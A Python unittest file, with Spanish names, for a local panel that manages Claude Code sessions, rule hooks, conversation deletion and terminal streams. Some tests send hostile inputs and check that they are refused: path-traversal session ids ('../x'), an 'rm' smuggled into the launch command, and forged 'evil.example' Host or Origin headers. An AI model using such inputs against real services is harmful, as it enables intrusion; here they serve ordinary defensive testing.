        self.assertEqual((self.puestos(datos), datos["activas"], datos["falta"]), ([False, False, False, None], False, True))
        self.assertEqual(datos["desactivar"], "managents reglas desactivar Demo")
        self.assertFalse(self.ajustes.exists() or reglas.carpeta(self.configuracion).exists())

    def test_activar_los_pone_de_verdad(self):
        estado, datos = self.activar()
        self.assertEqual((estado, self.puestos(datos), datos["falta"]), (200, [True, True, True, None], False))
        self.assertEqual(datos["hecho"][0], "Reglas puestas en Demo: 2 de 2.")
        self.assertIn("PreToolUse", json.loads(self.ajustes.read_text())["hooks"])
        self.assertEqual(self.puestos(self.mirar()), [True, True, True, None])

    def test_dice_que_hace_cada_regla(self):
        lectura, vetado = self.mirar()["reglas"]
        self.assertEqual((lectura["id"], lectura["tipo"], lectura["ficheros"], lectura["puesta"]), ("lectura:una", "lectura", ["*.sql"], True))
        self.assertEqual({clave: vetado[clave] for clave in ("id", "patron", "salta", "no_salta", "motivo", "ficheros")},
                         {clave: REGLA[clave] for clave in ("id", "patron", "salta", "no_salta", "motivo", "ficheros")})
        self.assertEqual(vetado["apagar"], "managents reglas apagar vetado Demo")
        self.assertIn("git", vetado["quien"])

    def test_se_enciende_una_apagada_y_desde_aqui_no_se_apaga(self):
        controles = reglas.Controles(self.panel._buscar("Demo"), self.configuracion)
        puestas = lambda datos: {regla["id"]: regla["puesta"] for regla in datos["reglas"]}
        controles.poner_regla("vetado", False)
        self.assertEqual(puestas(self.mirar()), {"lectura:una": True, "vetado": False})
        estado, datos = self.pedir("POST", "/api/regla", {"proyecto": "Demo", "regla": "vetado"})
        self.assertEqual((estado, puestas(datos)), (200, {"lectura:una": True, "vetado": True}))
        for mas in ({"puesta": False}, {"accion": "apagar"}, {"apagar": True}):
            with self.subTest(mas):
                self.pedir("POST", "/api/regla", {"proyecto": "Demo", "regla": "vetado", **mas})
                self.assertTrue(puestas(self.mirar())["vetado"])
        self.assertEqual(self.pedir("POST", "/api/regla", {"proyecto": "Demo", "regla": "otra"})[0], 409)
        self.assertEqual(self.pedir("POST", "/api/regla", {"proyecto": "Demo", "regla": "vetado"}, token="otra")[0], 403)

    def test_con_una_regla_rota_se_ven_los_controles_y_el_motivo(self):
        self.activar()
        (reglas.skills(self.configuracion) / "una" / "reglas.json").write_text(json.dumps({"reglas": [{**REGLA, "salta": ["nada"]}]}))
        datos = self.mirar()
        self.assertEqual((self.puestos(datos), datos["reglas"]), ([True, True, True, None], []))
        self.assertIn("tendría que saltar", datos["rota"])
        self.assertEqual(self.pedir("POST", "/api/regla", {"proyecto": "Demo", "regla": "vetado"})[0], 409)

    def test_sin_puerta_local_falta_y_sin_decir_las_pruebas_ya_no(self):
        privado = puerta.Situacion(puerta.LOCAL, "yo/demo", "main")
        with mock.patch.object(puerta, "situacion", return_value=puerta.Situacion(puerta.SIN_GITHUB)):
            self.activar()
        with mock.patch.object(puerta, "situacion", return_value=privado):
            datos = self.mirar()
            self.assertEqual((self.puestos(datos), datos["activas"], datos["falta"]), ([True, True, True, False], True, True))
            datos = self.activar()[1]
            self.assertEqual((self.puestos(datos)[-1], datos["falta"]), (False, False))
            self.assertIn("managents reglas pruebas", datos["controles"][-1]["detalle"])

    def test_si_no_se_puede_dice_por_que_y_no_deja_nada(self):
        self.version("2.1.200")
        estado, datos = self.activar()
        self.assertEqual(estado, 409)
        self.assertIn("2.1.295", datos["error"])
        self.assertFalse(self.ajustes.exists())
        self.panel.herramienta.claude = str(self.claude) + "-que-no-esta"
        self.assertIn("No se pudo ejecutar", self.activar()[1]["error"])

    def test_si_el_disco_no_deja_se_dice_y_no_es_un_error_interno(self):
        (self.repo / ".claude").write_text("un fichero donde va la carpeta")
        for metodo, ruta, cuerpo in (("GET", "/api/reglas?nombre=Demo", None), ("POST", "/api/reglas", {"proyecto": "Demo"})):
            estado, datos = self.pedir(metodo, ruta, cuerpo)
            self.assertEqual((estado, ".claude" in datos["error"]), (409, True), datos)

    def test_desde_aqui_no_se_afloja_nada(self):
        self.activar()
        for cuerpo in ({"accion": "desactivar"}, {"activar": False}, {"permitir": "x"}, {"ordenes": ["true"]}):
            with self.subTest(cuerpo):
                self.pedir("POST", "/api/reglas", {"proyecto": "Demo", **cuerpo})
                self.assertEqual(self.puestos(self.mirar()), [True, True, True, None])
        self.assertFalse((reglas.carpeta(self.configuracion) / "permisos").exists())

    def test_ni_sin_llave_ni_sin_carpeta(self):
        self.assertEqual(self.activar(token="otra")[0], 403)
        self.assertFalse(self.ajustes.exists())
        shutil.rmtree(self.repo)
        for metodo, ruta, cuerpo in (("GET", "/api/reglas?nombre=Demo", None), ("POST", "/api/reglas", {"proyecto": "Demo"})):
            estado, datos = self.pedir(metodo, ruta, cuerpo)
            self.assertEqual((estado, "Esta carpeta no existe" in datos["error"]), (409, True))


class PlanetasPorHilo(ConServidor):
    def test_tras_un_clear_hay_dos_sesiones_y_el_mismo_planeta(self):
        nueva = "33333333-3333-4333-8333-333333333333"
        carpeta = sesiones.carpeta_de_sesiones(self.repo, self.configuracion.sesiones)
        origen = {"type": "derived-from", "sessionId": nueva, "sessions": [{"id": ID, "via": "clear"}]}
        (carpeta / f"{nueva}.jsonl").write_text(json.dumps(origen) + "\n", encoding="utf-8")
        datos = self.pedir("GET", "/api/proyecto?nombre=Demo")[1]
        self.assertEqual({sesion["id"]: sesion["hilo"] for sesion in datos["sesiones"]}, {ID: ID, nueva: ID})
        (planeta,) = datos["planetas"]
        self.assertEqual((planeta["id"], planeta["sesion"], planeta["contexto"]), (ID, nueva, None))
        demo = self.pedir("GET", "/api/proyectos")[1]["proyectos"][0]
        self.assertEqual((demo["sesiones"], demo["planetas"]), (2, 1))


class BorrarConversaciones(ConServidor):
    def setUp(self):
        super().setUp()
        self.carpeta = sesiones.carpeta_de_sesiones(self.repo, self.configuracion.sesiones)
        with (self.carpeta / f"{ID}.jsonl").open("a", encoding="utf-8") as fichero:
            fichero.write(json.dumps({"type": "cost-state", "totalCostUSD": 1.5}) + "\n")
        (self.carpeta / ID / "subagents").mkdir(parents=True)
        (self.configuracion.sesiones.parent / "file-history" / ID).mkdir(parents=True)

    def borrar(self, sesion=ID, proyecto="Demo"):
        return self.pedir("POST", "/api/borrar", {"proyecto": proyecto, "sesion": sesion})

    def test_la_lista_dice_cuales_se_pueden_borrar(self):
        (sesion,) = self.pedir("GET", "/api/proyecto?nombre=Demo")[1]["sesiones"]
        self.assertIs(sesion["borrable"], True)

    def test_borrar_quita_la_conversacion_y_su_coste_sigue_en_el_libro(self):
        estado, datos = self.borrar()
        self.assertEqual((estado, datos), (200, {"borrada": ID}))
        self.assertFalse((self.carpeta / f"{ID}.jsonl").exists())
        self.assertFalse((self.carpeta / ID).exists())
        self.assertFalse((self.configuracion.sesiones.parent / "file-history" / ID).exists())
        self.assertEqual(self.pedir("GET", "/api/proyecto?nombre=Demo")[1]["sesiones"], [])
        self.assertEqual(self.pedir("GET", "/api/coste")[1]["proyectos"]["Demo"]["coste"], 1.5)

    def test_no_se_borra_una_conversacion_abierta_en_el_panel(self):
        estado, _ = self.pedir("POST", "/api/sesion", {"proyecto": "Demo", "reanudar": ID})
        self.assertEqual(estado, 200)
        estado, datos = self.borrar()
        self.assertEqual(estado, 409)
        self.assertIn("abierta en el panel", datos["error"])
        self.assertTrue((self.carpeta / f"{ID}.jsonl").is_file())

    def test_no_se_borra_una_que_no_es_del_proyecto_ni_lo_que_no_es_una_sesion(self):
        ajena = sesiones.carpeta_de_sesiones(self.repo.parent / "SinFicha", self.configuracion.sesiones)
        ajena.mkdir(parents=True)
        (ajena / f"{OTRO_ID}.jsonl").write_text("{}\n", encoding="utf-8")
        for malo in (OTRO_ID, "../x", "*"):
            with self.subTest(malo=malo):
                estado, datos = self.borrar(malo)
                self.assertEqual((estado, datos["error"]), (404, "«Demo» no tiene esa conversación."))
        self.assertTrue((ajena / f"{OTRO_ID}.jsonl").is_file())
        self.assertTrue((self.carpeta / f"{ID}.jsonl").is_file())
        estado, datos = self.borrar(proyecto="NoExiste")
        self.assertEqual(estado, 404)
        self.assertIn("No hay ningún proyecto llamado", datos["error"])


class SesionesDentro(ConServidor):
    """Lo que se abre dentro del panel: la orden de siempre, en una terminal propia."""

    def test_la_sesion_nueva_se_abre_dentro_con_su_identificador(self):
        estado, datos = self.pedir("POST", "/api/sesion", {"proyecto": "Demo"})
        self.assertEqual(estado, 200)
        nueva = datos["terminal"]["sesion"]
        self.assertTrue(sesiones.es_id(nueva))
        (pedida,) = self.abiertas.pedidas
        orden = pedida["orden"]
        self.assertEqual(orden[orden.index("--session-id") + 1], nueva)
        self.assertEqual(orden[-2:], ["-n", "Demo · 2026-11-12"])
        resumen = Path(orden[orden.index("--append-system-prompt-file") + 1])
        self.assertIn("Una cosa de prueba.", resumen.read_text(encoding="utf-8"))
        self.assertEqual(pedida["directorio"], self.repo)
        self.assertEqual(pedida["proyecto"], "Demo")
        self.assertEqual(pedida["titulo"], "Demo · 2026-11-12")
        self.assertEqual(pedida["sesion"], nueva)
        self.assertEqual(datos["terminal"]["titulo"], "Demo · 2026-11-12")
        self.assertEqual(datos["terminal"]["herramienta"], "claude-code")  # la franja de cuota la sigue
        self.assertIs(datos["terminal"]["viva"], True)
        self.assertEqual(self.lanzamientos, [])

    def test_la_sesion_no_hereda_las_marcas_de_otra_sesion_de_claude(self):
        marcas = {"CLAUDE_CODE_CHILD_SESSION": "1", "CLAUDECODE": "1", "MANAGENTS_DE_PRUEBA": "si"}
        with mock.patch.dict("os.environ", marcas):
            self.pedir("POST", "/api/sesion", {"proyecto": "Demo"})
            self.pedir("POST", "/api/ficha", {"proyecto": "SinFicha"})
        for pedida in self.abiertas.pedidas:
            self.assertEqual(pedida["entorno"].get("MANAGENTS_DE_PRUEBA"), "si")
            self.assertNotIn("CLAUDE_CODE_CHILD_SESSION", pedida["entorno"])
            self.assertNotIn("CLAUDECODE", pedida["entorno"])
        self.assertEqual(len(self.abiertas.pedidas), 2)

    def test_cada_sesion_nueva_nace_con_un_identificador_distinto(self):
        _, una = self.pedir("POST", "/api/sesion", {"proyecto": "Demo"})
        _, otra = self.pedir("POST", "/api/sesion", {"proyecto": "Demo"})
        self.assertNotEqual(una["terminal"]["sesion"], otra["terminal"]["sesion"])
        self.assertNotEqual(una["terminal"]["id"], otra["terminal"]["id"])

    def test_reanudar_dentro_lleva_el_identificador(self):
        estado, datos = self.pedir("POST", "/api/sesion", {"proyecto": "Demo", "reanudar": ID})
        self.assertEqual(estado, 200)
        (pedida,) = self.abiertas.pedidas
        self.assertEqual(pedida["orden"][-2:], ["--resume", ID])
        self.assertNotIn("--session-id", pedida["orden"])
        self.assertEqual(datos["terminal"]["sesion"], ID)
        self.assertEqual(datos["terminal"]["titulo"], "Una sesión")

    def test_reanudar_una_sesion_sin_titulo_le_pone_uno(self):
        registros = sesiones.carpeta_de_sesiones(self.repo, self.configuracion.sesiones)
        (registros / f"{OTRO_ID}.jsonl").write_text(
            json.dumps({"type": "assistant", "isSidechain": False, "timestamp": "2026-11-11T10:00:00.000Z"}) + "\n",
            encoding="utf-8",
        )
        estado, datos = self.pedir("POST", "/api/sesion", {"proyecto": "Demo", "reanudar": OTRO_ID})
        self.assertEqual(estado, 200)
        self.assertEqual(datos["terminal"]["titulo"], "Sin título")

    def test_volver_a_la_que_nace_de_un_clear_lleva_a_su_terminal_aunque_no_este_en_la_lista(self):
        nueva = "44444444-4444-4444-8444-444444444444"
        terminal = self.pedir("POST", "/api/sesion", {"proyecto": "Demo", "reanudar": ID})[1]["terminal"]
        self.panel.abiertas.anotar(terminal["id"], {}, sesion=nueva)
        estado, datos = self.pedir("POST", "/api/sesion", {"proyecto": "Demo", "reanudar": nueva})
        self.assertEqual((estado, datos["terminal"]["id"]), (200, terminal["id"]))
        self.assertEqual(self.pedir("POST", "/api/sesion", {"proyecto": "Demo", "reanudar": nueva, "fuera": True})[0], 404)

    def test_reanudar_una_sesion_ya_abierta_lleva_a_la_misma_terminal(self):
        _, primera = self.pedir("POST", "/api/sesion", {"proyecto": "Demo", "reanudar": ID})
        _, segunda = self.pedir("POST", "/api/sesion", {"proyecto": "Demo", "reanudar": ID})
        self.assertEqual(primera["terminal"]["id"], segunda["terminal"]["id"])
        self.assertEqual(len(self.abiertas.pedidas), 1)

    def test_dos_reanudaciones_a_la_vez_abren_una_sola_terminal(self):
        self.abiertas.pausa = 0.2
        respuestas = []

        def reanudar():
            respuestas.append(self.pedir("POST", "/api/sesion", {"proyecto": "Demo", "reanudar": ID}))

        hilos = [threading.Thread(target=reanudar) for _ in range(2)]
        for hilo in hilos:
            hilo.start()
        for hilo in hilos:
            hilo.join()

        self.assertEqual([estado for estado, _ in respuestas], [200, 200])
        self.assertEqual(len({datos["terminal"]["id"] for _, datos in respuestas}), 1)
        self.assertEqual(len(self.abiertas.pedidas), 1)

    def test_con_fuera_se_abre_en_konsole(self):
        estado, datos = self.pedir("POST", "/api/sesion", {"proyecto": "Demo", "fuera": True})
        self.assertEqual(estado, 200)
        self.assertEqual(datos, {"abierta": True})
        self.assertEqual(len(self.lanzamientos), 1)
        self.assertEqual(self.abiertas.pedidas, [])

    def test_la_ficha_se_redacta_dentro(self):
        estado, datos = self.pedir("POST", "/api/ficha", {"proyecto": "SinFicha"})
        self.assertEqual(estado, 200)
        self.assertIsNone(datos["terminal"]["sesion"])
        self.assertEqual(datos["terminal"]["titulo"], "Ficha · SinFicha")
        self.assertEqual(datos["terminal"]["proyecto"], "SinFicha")
        (pedida,) = self.abiertas.pedidas
        self.assertIn("Ficha · SinFicha", pedida["orden"])
        self.assertEqual(pedida["directorio"].name, "SinFicha")
        self.assertEqual(self.lanzamientos, [])

    def test_la_ficha_con_fuera_se_redacta_en_konsole(self):
        estado, datos = self.pedir("POST", "/api/ficha", {"proyecto": "SinFicha", "fuera": True})
        self.assertEqual(datos, {"abierta": True})
        self.assertEqual(self.abiertas.pedidas, [])

    def test_lo_que_mande_el_navegador_de_mas_no_llega_a_la_orden(self):
        cuerpo = {"proyecto": "Demo", "orden": ["rm"], "modelo": "--bare", "nueva": "x"}
        estado, _ = self.pedir("POST", "/api/sesion", cuerpo)
        self.assertEqual(estado, 200)
        orden = self.abiertas.pedidas[0]["orden"]
        for intruso in ("rm", "--bare", "x"):
            self.assertNotIn(intruso, orden)

    def test_sin_ficha_o_con_sesion_ajena_no_se_abre_nada(self):
        estado, _ = self.pedir("POST", "/api/sesion", {"proyecto": "SinFicha"})
        self.assertEqual(estado, 409)
        estado, _ = self.pedir("POST", "/api/sesion", {"proyecto": "Demo", "reanudar": OTRO_ID})
        self.assertEqual(estado, 404)
        estado, _ = self.pedir("POST", "/api/ficha", {"proyecto": "Demo"})
        self.assertEqual(estado, 409)
        self.assertEqual(self.abiertas.pedidas, [])

    def test_no_se_abre_nada_en_un_proyecto_cuya_carpeta_no_existe(self):
        self.repo.rmdir()
        estado, datos = self.pedir("POST", "/api/sesion", {"proyecto": "Demo"})
        self.assertEqual(estado, 409)
        self.assertIn(str(self.repo), datos["error"])
        self.assertEqual(self.abiertas.pedidas, [])

    def test_si_la_terminal_de_dentro_no_arranca_se_dice_por_que(self):
        def falla(*argumentos, **mas):
            raise OSError("no quedan pseudoterminales")

        self.abiertas.abrir = falla
        estado, datos = self.pedir("POST", "/api/sesion", {"proyecto": "Demo"})
        self.assertEqual(estado, 500)
        self.assertIn("No se pudo abrir la terminal: no quedan pseudoterminales", datos["error"])


class EnVivo(ConServidor):
    """Cada sesión de dentro lleva sus ganchos, y lo que toca llega por el flujo de las terminales."""

    def abrir(self, **cuerpo):
        estado, datos = self.pedir("POST", "/api/sesion", {"proyecto": "Demo", **cuerpo})
        self.assertEqual(estado, 200)
        orden = self.abiertas.pedidas[-1]["orden"]
        ajustes = Path(orden[orden.index("--settings") + 1])
        gancho = json.loads(ajustes.read_text(encoding="utf-8"))["hooks"]["PreToolUse"][0]["hooks"][0]["command"]
        return datos["terminal"], ajustes, Path(gancho.split()[-1])

    def vivo_de(self, respuesta, identificador, condicion=lambda vivo: True):
        sucesos = self.hasta(
            respuesta, lambda s: s["t"] == "vivo" and s["id"] == identificador and condicion(s["vivo"])
        )
        return sucesos[-1]["vivo"]

    def test_la_sesion_de_dentro_lleva_sus_propios_ganchos(self):
        _, ajustes, avisos = self.abrir()
        carpeta = self.configuracion.cache / "vivo"
        self.assertEqual((ajustes.parent, avisos.parent), (carpeta, carpeta))
        self.assertTrue(avisos.exists())
        ganchos = json.loads(ajustes.read_text(encoding="utf-8"))["hooks"]
        self.assertIn(str(vivo.GANCHO), ganchos["Stop"][0]["hooks"][0]["command"])

    def test_cada_sesion_tiene_sus_ficheros(self):
        _, ajustes, avisos = self.abrir()
        _, otros, otros_avisos = self.abrir()
        self.assertNotEqual((ajustes, avisos), (otros, otros_avisos))

    def test_la_ficha_de_dentro_tambien_los_lleva_y_konsole_no(self):
        self.pedir("POST", "/api/ficha", {"proyecto": "SinFicha"})
        self.assertIn("--settings", self.abiertas.pedidas[-1]["orden"])
        self.pedir("POST", "/api/sesion", {"proyecto": "Demo", "fuera": True})
        self.pedir("POST", "/api/ficha", {"proyecto": "SinFicha", "fuera": True})
        for _, orden in self.lanzamientos:
            self.assertNotIn("--settings", orden)
        self.assertEqual(len(self.lanzamientos), 2)

    def test_una_sesion_reanudada_llega_con_su_contexto(self):
        terminal, _, _ = self.abrir(reanudar=ID)
        ahora = self.vivo_de(self.flujo(), terminal["id"])
        self.assertEqual((ahora["sesion"], ahora["contexto"], ahora["aviso"]), (ID, 200_000, 150_000))
        self.assertEqual(ahora["archivos"], {"editados": 0, "leidos": 0, "lista": []})

    def test_lo_que_avisa_el_gancho_llega_por_el_flujo(self):
        terminal, _, avisos = self.abrir()
        respuesta = self.flujo()
        self.hasta(respuesta, al_dia)
        apunte = {
            "s": "antes", "t": time.time(), "sesion": terminal["sesion"], "h": "Edit", "id": "t1",
            "ruta": str(self.repo / "managents" / "vivo.py"),
        }
        with open(avisos, "a", encoding="utf-8") as fichero:
            fichero.write(json.dumps(apunte) + "\n")
        self.panel.vigia.paso()
        ahora = self.vivo_de(respuesta, terminal["id"], lambda vivo: vivo["archivos"]["lista"])
        (archivo,) = ahora["archivos"]["lista"]
        self.assertEqual((archivo["ruta"], archivo["ahora"], archivo["accion"]), ("managents/vivo.py", True, "editando"))

    def test_el_gancho_de_verdad_avisa_al_panel(self):
        terminal, ajustes, _ = self.abrir()
        respuesta = self.flujo()
        self.hasta(respuesta, al_dia)
        gancho = json.loads(ajustes.read_text(encoding="utf-8"))["hooks"]["PostToolUse"][0]["hooks"][0]["command"]
        aviso = {
            "hook_event_name": "PostToolUse", "session_id": terminal["sesion"], "tool_name": "Read",
            "tool_input": {"file_path": str(self.repo / "LEEME.md")}, "tool_use_id": "t1",
        }
        subprocess.run(gancho, shell=True, input=json.dumps(aviso), text=True, check=True, timeout=20)
        ahora = self.vivo_de(respuesta, terminal["id"], lambda vivo: vivo["archivos"]["lista"])  # lo ve el vigía solo
        self.assertEqual(ahora["archivos"]["lista"][0]["ruta"], "LEEME.md")
        self.assertEqual(ahora["archivos"]["leidos"], 1)

    def test_tras_borrar_la_conversacion_reanudar_la_nueva_lleva_a_la_misma_terminal(self):
        terminal, _, avisos = self.abrir(reanudar=ID)
        registros = sesiones.carpeta_de_sesiones(self.repo, self.configuracion.sesiones)
        (registros / f"{OTRO_ID}.jsonl").write_text(
            json.dumps({"type": "assistant", "isSidechain": False, "timestamp": "2026-11-12T10:00:00.000Z"}) + "\n",
            encoding="utf-8",
        )
        with open(avisos, "a", encoding="utf-8") as fichero:
            fichero.write(json.dumps({"s": "inicio", "t": time.time(), "sesion": OTRO_ID, "origen": "clear"}) + "\n")
        self.panel.vigia.paso()

        _, datos = self.pedir("POST", "/api/sesion", {"proyecto": "Demo", "reanudar": OTRO_ID})

        self.assertEqual(datos["terminal"]["id"], terminal["id"])
        self.assertEqual(datos["terminal"]["sesion"], OTRO_ID)
        self.assertEqual(len(self.abiertas.pedidas), 1)

    def test_cerrar_la_terminal_borra_sus_ficheros(self):
        terminal, ajustes, avisos = self.abrir()
        self.assertEqual(self.pedir("POST", "/api/terminal", {"id": terminal["id"], "accion": "cerrar"})[0], 200)
        self.assertFalse(ajustes.exists() or avisos.exists())

    def test_si_la_terminal_no_arranca_no_quedan_ficheros(self):
        def falla(*argumentos, **mas):
            raise OSError("sin pseudoterminales")

        self.abiertas.abrir = falla
        estado, _ = self.pedir("POST", "/api/sesion", {"proyecto": "Demo"})
        self.assertEqual(estado, 500)
        self.assertEqual(list((self.configuracion.cache / "vivo").iterdir()), [])

    def test_al_parar_el_panel_no_queda_nada(self):
        _, ajustes, avisos = self.abrir()
        self.panel.parar()
        self.assertFalse(ajustes.exists() or avisos.exists())
        self.assertEqual(self.abiertas.lista(), [])


class TerminalesDelPanel(ConServidor):
    """Lo que el panel hace con una terminal ya abierta, sin HTTP."""

    def setUp(self):
        super().setUp()
        self.panel = self.servidor.panel
        self.cola = self.abiertas.suscribir()
        self.id = self.abiertas.abrir("Demo", "prueba", self.repo, ["x"])["id"]

    def llega(self, texto, plazo=5):
        """Espera a que la terminal pinte ese texto."""
        salida, fin = b"", time.monotonic() + plazo
        while time.monotonic() < fin:
            try:
                suceso = self.cola.get(timeout=0.1)
            except queue.Empty:
                continue
            if suceso["t"] == "salida":
                salida += base64.b64decode(suceso["d"])
            if texto in salida:
                return
        self.fail(f"No llegó {texto!r}: {salida!r}")

    def falla(self, estado, mensaje, accion, *argumentos):
        with self.assertRaises(servidor.Fallo) as fallo:
            accion(*argumentos)
        self.assertEqual(fallo.exception.estado, estado)
        self.assertEqual(fallo.exception.mensaje, mensaje)

    def test_teclear_escribe_en_la_terminal(self):
        self.assertEqual(self.panel.teclear(self.id, "año\n"), {"hecho": True})
        self.llega("año".encode())

    def test_teclear_no_se_atraganta_con_un_caracter_roto(self):
        self.assertEqual(self.panel.teclear(self.id, "a\ud800b\n"), {"hecho": True})
        self.llega(b"a?b")

    def test_redimensionar_y_cerrar_responden_hecho(self):
        self.assertEqual(self.panel.redimensionar(self.id, 40, 100), {"hecho": True})
        self.assertEqual(self.panel.cerrar_terminal(self.id), {"hecho": True})
        self.assertEqual(self.abiertas.lista(), [])

    def test_una_terminal_que_no_existe_da_404(self):
        mensaje = "Esa terminal ya no está abierta."
        self.falla(404, mensaje, self.panel.teclear, "nada", "x")
        self.falla(404, mensaje, self.panel.redimensionar, "nada", 40, 100)
        self.falla(404, mensaje, self.panel.cerrar_terminal, "nada")

    def test_teclear_en_una_sesion_que_ya_termino_da_409(self):
        terminada = terminales.Terminales.abrir(self.abiertas, "Demo", "fin", self.repo, ["true"])["id"]
        fin = time.monotonic() + 5
        while self.abiertas.lista()[-1]["viva"] and time.monotonic() < fin:
            time.sleep(0.02)
        self.falla(409, "Esa sesión ya terminó.", self.panel.teclear, terminada, "x")


def al_dia(suceso):
    return suceso["t"] == "al_dia"


class TerminalesPorHttp(ConServidor):
    """El flujo de las terminales y lo que la página puede hacer con una: teclas, tamaño y cierre."""

    def setUp(self):
        super().setUp()
        self.id = self.abiertas.abrir("Demo", "prueba", self.repo, ["x"])["id"]

    def terminal(self, **cuerpo):
        return self.pedir("POST", "/api/terminal", {"id": self.id, **cuerpo})

    def test_el_flujo_exige_la_llave(self):
        for mal in ({"token": None}, {"host": "evil.example"}, {"origen": "http://evil.example"}):
            with self.subTest(mal=mal):
                estado, _ = self.pedir("GET", "/api/terminales/flujo", **mal)
                self.assertEqual(estado, 403)
        self.assertEqual(self.abiertas.escuchan, 0)

    def test_el_flujo_es_de_lineas_json_y_lleva_las_cabeceras_de_seguridad(self):
        respuesta = self.flujo()
        self.assertEqual(respuesta.status, 200)
        self.assertEqual(respuesta.getheader("Content-Type"), "application/x-ndjson; charset=utf-8")
        self.assertIsNone(respuesta.getheader("Content-Length"))
        self.assertEqual(respuesta.getheader("Connection"), "close")
        self.assertEqual(respuesta.getheader("Cache-Control"), "no-store")
        self.assertEqual(respuesta.getheader("X-Content-Type-Options"), "nosniff")
        self.assertEqual(respuesta.getheader("Content-Security-Policy"), servidor.POLITICA)

    def test_el_flujo_trae_lo_abierto_y_luego_lo_que_pase(self):
        respuesta = self.flujo()
        foto = self.hasta(respuesta, al_dia)
        altas = [suceso["terminal"] for suceso in foto if suceso["t"] == "alta"]
        self.assertEqual([(alta["id"], alta["titulo"]) for alta in altas], [(self.id, "prueba")])

        self.assertEqual(self.terminal(accion="teclas", datos="hola\n"), (200, {"hecho": True}))

        pintado = []

        def ya_esta(suceso):
            if suceso["t"] == "salida":
                pintado.append(base64.b64decode(suceso["d"]))
            return b"hola" in b"".join(pintado)

        self.hasta(respuesta, ya_esta)

    def test_el_flujo_late_cuando_no_pasa_nada(self):
        with mock.patch.object(servidor, "LATIDO", 0.05):
            self.hasta(self.flujo(), lambda suceso: suceso == {"t": "latido"})

    def test_un_flujo_abandonado_se_retira(self):
        with mock.patch.object(servidor, "LATIDO", 0.05):
            respuesta = self.flujo()
            self.hasta(respuesta, al_dia)
            self.assertEqual(self.abiertas.escuchan, 1)
            respuesta.close()
            self.espera(lambda: self.abiertas.escuchan == 0)

    def test_un_flujo_abierto_sigue_suscrito_aunque_no_pase_nada(self):
        with mock.patch.object(servidor, "LATIDO", 0.05):
            respuesta = self.flujo()
            self.hasta(respuesta, al_dia)
            for _ in range(5):
                self.hasta(respuesta, lambda suceso: suceso == {"t": "latido"})
            self.assertEqual(self.abiertas.escuchan, 1)

    def test_un_flujo_que_nadie_lee_se_retira(self):
        ruido = [PY, "-c", "while True: print('x' * 4000)"]
        sin_tope = mock.patch.object(terminales, "ATRASO", 10**9)
        with mock.patch.object(servidor, "ESPERA_DE_ENVIO", 0.2), sin_tope:
            respuesta = self.flujo()
            self.hasta(respuesta, al_dia)
            # Desde aquí la página deja de leer sin cerrar la conexión, y la terminal no para de pintar.
            terminales.Terminales.abrir(self.abiertas, "Demo", "ruido", self.repo, ruido)
            self.espera(lambda: self.abiertas.escuchan == 0, plazo=30)
            self.assertFalse(respuesta.closed)

    def test_a_un_flujo_atrasado_se_le_corta_y_se_cierra(self):
        ruido = [PY, "-c", "while True: print('x' * 4000)"]
        with mock.patch.object(terminales, "ATRASO", 50):
            respuesta = self.flujo()
            self.hasta(respuesta, al_dia)
            # La página deja de leer mientras la terminal no para de pintar: se le corta el flujo…
            ruidosa = terminales.Terminales.abrir(self.abiertas, "Demo", "ruido", self.repo, ruido)["id"]
            self.espera(lambda: self.abiertas.escuchan == 0, plazo=30)
        self.abiertas.cerrar(ruidosa)
        # …y, cuando vuelve a leer, lo que le quedaba por recibir acaba con el cierre de la conexión.
        while respuesta.readline():
            pass
        self.assertTrue(respuesta.isclosed())

    def test_las_teclas_exigen_la_llave(self):
        cuerpo = {"id": self.id, "accion": "teclas", "datos": "x"}
        for mal in ({"token": None}, {"host": "evil.example"}, {"origen": "http://evil.example"}):
            with self.subTest(mal=mal):
                estado, _ = self.pedir("POST", "/api/terminal", cuerpo, **mal)
                self.assertEqual(estado, 403)

    def test_teclas_a_una_terminal_que_no_existe(self):
        estado, datos = self.pedir("POST", "/api/terminal", {"id": "nada", "accion": "teclas", "datos": "x"})
        self.assertEqual(estado, 404)
        self.assertEqual(datos["error"], "Esa terminal ya no está abierta.")

    def test_teclas_a_una_sesion_que_ya_termino(self):
        terminada = terminales.Terminales.abrir(self.abiertas, "Demo", "fin", self.repo, ["true"])["id"]
        self.espera(lambda: not self.abiertas.lista()[-1]["viva"])
        estado, datos = self.pedir("POST", "/api/terminal", {"id": terminada, "accion": "teclas", "datos": "x"})
        self.assertEqual(estado, 409)
        self.assertEqual(datos["error"], "Esa sesión ya terminó.")

    def test_las_teclas_tienen_que_ser_texto(self):
        for datos in (None, "", 7, ["x"]):
            with self.subTest(datos=datos):
                estado, _ = self.terminal(accion="teclas", datos=datos)
                self.assertEqual(estado, 400)

    def test_el_tamano_del_hueco_que_manda_la_pagina_se_recuerda_para_abrir(self):
        cuerpo = {"id": "nada", "accion": "teclas", "datos": "x"}
        self.pedir("POST", "/api/terminal", cuerpo, tamano="41,133")
        descripcion = terminales.Terminales.abrir(self.abiertas, "Demo", "t", self.repo, ["cat"])
        self.assertEqual((descripcion["filas"], descripcion["columnas"]), (41, 133))

    def test_un_tamano_del_hueco_roto_se_ignora(self):
        cuerpo = {"id": "nada", "accion": "teclas", "datos": "x"}
        for mal in ("x", "1,2,3", "0,0", "30,99999", "30"):
            with self.subTest(mal=mal):
                self.pedir("POST", "/api/terminal", cuerpo, tamano=mal)
                descripcion = terminales.Terminales.abrir(self.abiertas, "Demo", "t", self.repo, ["cat"])
                self.assertEqual((descripcion["filas"], descripcion["columnas"]), (30, 120))

    def test_cambiar_el_tamano(self):
        self.assertEqual(self.terminal(accion="tamano", filas=40, columnas=100), (200, {"hecho": True}))

    def test_los_tamanos_del_borde_valen(self):
        for filas, columnas in ((2, 2), (500, 1000)):
            with self.subTest(filas=filas, columnas=columnas):
                estado, _ = self.terminal(accion="tamano", filas=filas, columnas=columnas)
                self.assertEqual(estado, 200)

    def test_un_tamano_absurdo_da_400(self):
        absurdos = ((0, 100), (40, -1), (1, 100), (40, 1), (501, 100), (40, 1001), (True, 100), ("40", 100), (40.5, 100))
        for filas, columnas in absurdos:
            with self.subTest(filas=filas, columnas=columnas):
                estado, _ = self.terminal(accion="tamano", filas=filas, columnas=columnas)
                self.assertEqual(estado, 400)

    def test_cerrar_la_quita_del_flujo(self):
        respuesta = self.flujo()
        self.hasta(respuesta, al_dia)
        self.assertEqual(self.terminal(accion="cerrar"), (200, {"hecho": True}))
        self.hasta(respuesta, lambda suceso: suceso == {"t": "baja", "id": self.id})
        self.assertEqual(self.abiertas.lista(), [])

